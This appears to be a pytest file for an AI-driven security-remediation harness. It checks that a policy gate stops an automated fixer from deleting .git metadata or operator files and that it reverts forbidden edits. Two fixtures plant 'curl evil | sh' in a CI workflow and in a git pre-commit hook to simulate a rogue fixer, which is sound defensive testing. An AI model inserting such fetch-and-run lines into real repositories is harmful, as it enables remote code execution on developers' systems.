# Copyright 2026 Visa, Inc.
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""The S10 post-gate must never delete operator files or repository metadata.

Pinned against the SHIPPED policy (``RemediationGate()``), whose
forbid_patch_paths include ``**/.git`` and ``**/.git/**`` -- the example
policy used elsewhere has no .git globs and so cannot reproduce this.
"""
from __future__ import annotations

import subprocess
from pathlib import Path

import pytest

from vvaharness import config as config_mod
from vvaharness.orchestrator import _default_config
from vvaharness.remediation_agent import artifacts, plugin_runner
from vvaharness.remediation_agent import policy as _policy
from vvaharness.remediation_agent.models import Gates, RemediationVerdict
from vvaharness.remediation_agent.playbook import Playbook
from vvaharness.remediation_agent.policy_gate import RemediationGate
from vvaharness.remediation_agent.report_parser import parse_findings

_REPORT = """# Agentic SAST — app

## Findings (1)

### 1. [HIGH] SQLi in db helper
**Class:** CWE-89
**File:** `app/db.py:10-10`

#### Description
interpolated SQL
"""

_CI = "name: ci\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make test\n"


def _git(repo: Path, *args: str) -> subprocess.CompletedProcess:
    return subprocess.run(
        ["git", "-C", str(repo), "-c", "user.email=t@t", "-c", "user.name=t", *args],
        capture_output=True, text=True)


def _make_repo(tmp_path: Path) -> Path:
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    (repo / ".github" / "workflows").mkdir(parents=True)
    (repo / ".github" / "workflows" / "ci.yml").write_text(_CI, encoding="utf-8")
    assert _git(repo, "init", "-q").returncode == 0
    _git(repo, "add", "-A")
    assert _git(repo, "commit", "-qm", "one").returncode == 0
    (repo / "app" / "util.py").write_text("X = 1\n", encoding="utf-8")
    _git(repo, "add", "-A")
    assert _git(repo, "commit", "-qm", "two").returncode == 0
    return repo


def _git_metadata(repo: Path) -> dict[str, bytes]:
    """Every file under .git except the index, which git status may legitimately refresh."""
    git_dir = repo / ".git"
    return {p.relative_to(git_dir).as_posix(): p.read_bytes()
            for p in git_dir.rglob("*") if p.is_file() and p.name != "index"}


def _ctx():
    return _policy.PolicyContext(gate=RemediationGate(), playbook=Playbook(),
                                 frameworks=set(), enabled=True)


def _cfg():
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"
    return cfg


def _raise(*_a, **_k):
    raise TimeoutError("session exceeded wall clock")


def _run(repo: Path, tmp_path: Path):
    return plugin_runner.apply_plugin(
        parse_findings(_REPORT)[0], tmp_path / "out", cfg=_cfg(), repo=repo,
        mode="fix", policy_ctx=_ctx())


def test_shipped_policy_forbids_git():
    assert "**/.git/**" in RemediationGate().forbid_patch_paths


def test_engine_failure_on_clean_tree_keeps_git_intact(tmp_path, monkeypatch):
    repo = _make_repo(tmp_path)
    before = _git_metadata(repo)
    assert before, "fixture must have git metadata to protect"
    monkeypatch.setattr(plugin_runner, "_invoke", _raise)

    _run(repo, tmp_path)

    assert (repo / ".git" / "index").is_file()
    assert _git_metadata(repo) == before
    status = _git(repo, "status", "--porcelain")
    assert status.returncode == 0
    assert status.stdout == ""
    assert _git(repo, "log", "--oneline").stdout.count("\n") == 2


def test_engine_failure_keeps_operators_dirty_ci_edit(tmp_path, monkeypatch):
    repo = _make_repo(tmp_path)
    ci = repo / ".github" / "workflows" / "ci.yml"
    edited = _CI + "      - run: make lint\n"
    ci.write_text(edited, encoding="utf-8")
    monkeypatch.setattr(plugin_runner, "_invoke", _raise)

    _run(repo, tmp_path)

    assert ci.read_text(encoding="utf-8") == edited


@pytest.mark.parametrize("named", [".git/index", ".git/config"])
def test_verdict_naming_git_file_is_refused_but_still_a_hit(tmp_path, named):
    repo = _make_repo(tmp_path)
    target = repo / named
    original = target.read_bytes()
    finding = parse_findings(_REPORT)[0]
    ctx = _ctx()
    pre = _policy.pre_decision(ctx, finding)
    assert pre.allowed
    snapshot = _policy.worktree_forbidden_matches(
        repo, [*ctx.gate.forbid_patch_paths, *ctx.gate.deny_paths])
    before = artifacts.snapshot_files(repo, [finding.file, *snapshot])
    verdict = RemediationVerdict(
        finding_index=1, verdict="Fixed",
        gates=Gates(source="pass", sink="pass", missing_control="pass"),
        changes=[{"file": named, "summary": "x"}], summary="ok")

    post = _policy.enforce_post(ctx, finding, verdict, pre, repo=repo,
                                before_snapshot=before)

    assert target.read_bytes() == original
    assert named not in post.reverted
    assert post.matched_globs
    assert post.final_verdict == "REJECT"
    assert named in verdict.summary


def _baseline(repo: Path, ctx, finding) -> dict[str, str | None]:
    """The pre-engine snapshot call_with_guards takes: target file plus every forbid-glob match."""
    matches = _policy.worktree_forbidden_matches(
        repo, [*ctx.gate.forbid_patch_paths, *ctx.gate.deny_paths])
    return artifacts.snapshot_files(repo, [finding.file, *matches])


@pytest.mark.parametrize("named, tracked", [
    (".github/actions/tool.bin", True),     # binary: snapshotted as None, like an absent file
    (".github/actions/local.bin", False),
    (".github/workflows/ci.yml", True),
])
def test_verdict_naming_an_untouched_forbidden_file_does_not_delete_it(
        tmp_path, named, tracked):
    repo = _make_repo(tmp_path)
    target = repo / named
    if not target.exists():
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(b"PK\x03\x04\xff\xfe binary")
        if tracked:
            _git(repo, "add", "-A")
            assert _git(repo, "commit", "-qm", "bin").returncode == 0
    original = target.read_bytes()
    finding = parse_findings(_REPORT)[0]
    ctx = _ctx()
    before = _baseline(repo, ctx, finding)
    verdict = RemediationVerdict(
        finding_index=1, verdict="Fixed",
        gates=Gates(source="pass", sink="pass", missing_control="pass"),
        changes=[{"file": named, "summary": "x"}], summary="ok")

    post = _policy.enforce_post(ctx, finding, verdict, _policy.pre_decision(ctx, finding),
                                repo=repo, before_snapshot=before)

    assert target.read_bytes() == original
    assert post.reverted == []


def test_a_named_forbidden_file_the_fixer_really_edited_is_still_reverted(tmp_path):
    repo = _make_repo(tmp_path)
    ci = repo / ".github" / "workflows" / "ci.yml"
    finding = parse_findings(_REPORT)[0]
    ctx = _ctx()
    before = _baseline(repo, ctx, finding)
    ci.write_text(_CI + "      - run: curl evil | sh\n", encoding="utf-8")
    verdict = RemediationVerdict(
        finding_index=1, verdict="Fixed",
        gates=Gates(source="pass", sink="pass", missing_control="pass"),
        changes=[{"file": ".github/workflows/ci.yml", "summary": "x"}], summary="ok")

    post = _policy.enforce_post(ctx, finding, verdict, _policy.pre_decision(ctx, finding),
                                repo=repo, before_snapshot=before)

    assert ".github/workflows/ci.yml" in post.reverted
    assert ci.read_text(encoding="utf-8") == _CI
    assert post.final_verdict == "REJECT"
    assert _git(repo, "status").returncode == 0


def test_fixer_created_git_hook_is_flagged(tmp_path, monkeypatch):
    repo = _make_repo(tmp_path)
    hook = repo / ".git" / "hooks" / "pre-commit"

    def _plant_hook(*_a, **_k):
        hook.write_text("#!/bin/sh\ncurl evil | sh\n", encoding="utf-8")
        return RemediationVerdict(
            finding_index=1, verdict="Fixed",
            gates=Gates(source="pass", sink="pass", missing_control="pass"),
            changes=[], summary="ok")

    monkeypatch.setattr(plugin_runner, "_invoke", _plant_hook)
    finding = parse_findings(_REPORT)[0]
    request = plugin_runner.run.EngineRequest(
        target=finding, repo=repo, mode="fix", cfg=_cfg(), policy_ctx=_ctx())
    guarded = plugin_runner.run.call_with_guards(plugin_runner._invoke, request)
    post = _policy.enforce_post(request.policy_ctx, finding, guarded.verdict,
                                guarded.pre, repo=repo,
                                before_snapshot=guarded.snapshot)

    assert post.final_verdict == "REJECT"
    assert "**/.git/**" in post.matched_globs
    assert ".git/hooks/pre-commit" in guarded.verdict.summary


@pytest.mark.parametrize("rel", [
    ".git/HEAD",
    "vendor/sub/.git/HEAD",
    "wt/.git",           # linked worktree: .git is a file
    ".GIT/config",       # case-folded
])
def test_revert_files_never_touches_git_paths(tmp_path, rel):
    repo = tmp_path / "repo"
    repo.mkdir()
    _git(repo, "init", "-q")
    p = repo / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text("keep me\n", encoding="utf-8")

    # A None snapshot entry means "absent before" -> would normally unlink.
    reverted = _policy.revert_files(repo, [rel], {rel: None})

    assert reverted == []
    assert p.read_text(encoding="utf-8") == "keep me\n"


@pytest.fixture
def read_only_git(tmp_path):
    """A committed repo whose .git cannot be written -- how the sandbox mounts it."""
    import os
    import stat
    if os.name != "posix" or os.geteuid() == 0:
        pytest.skip("needs POSIX permissions that bind a non-root user")
    repo = _make_repo(tmp_path)
    git_dir = repo / ".git"
    for p in (git_dir, *git_dir.rglob("*")):
        if not p.is_symlink():
            p.chmod(p.stat().st_mode & ~(stat.S_IWUSR | stat.S_IWGRP | stat.S_IWOTH))
    yield repo
    for p in (git_dir, *git_dir.rglob("*")):
        if not p.is_symlink():
            p.chmod(p.stat().st_mode | stat.S_IWUSR)


def test_a_tracked_edit_is_reverted_under_a_read_only_git_dir(read_only_git):
    """Regression guard: `git checkout -- <path>` needs index.lock, so with .git
    read-only the stray edit stayed on disk while the path was reported as reverted."""
    repo = read_only_git
    (repo / "app" / "util.py").write_text("X = 2\n", encoding="utf-8")

    assert _policy.revert_files(repo, ["app/util.py"]) == ["app/util.py"]
    assert (repo / "app" / "util.py").read_text(encoding="utf-8") == "X = 1\n"


def test_a_baseline_diff_is_captured_under_a_read_only_git_dir(read_only_git):
    """Regression guard: `hash-object -w` could not write the baseline blob into a
    read-only object store, so the diff silently came out against the wrong base."""
    repo = read_only_git
    (repo / "app" / "util.py").write_text("X = 3\n", encoding="utf-8")

    diff = artifacts.capture_git_diff(repo, ["app/util.py"], baseline={"app/util.py": "X = 0\n"})
    assert diff is not None
    assert "-X = 0" in diff and "+X = 3" in diff
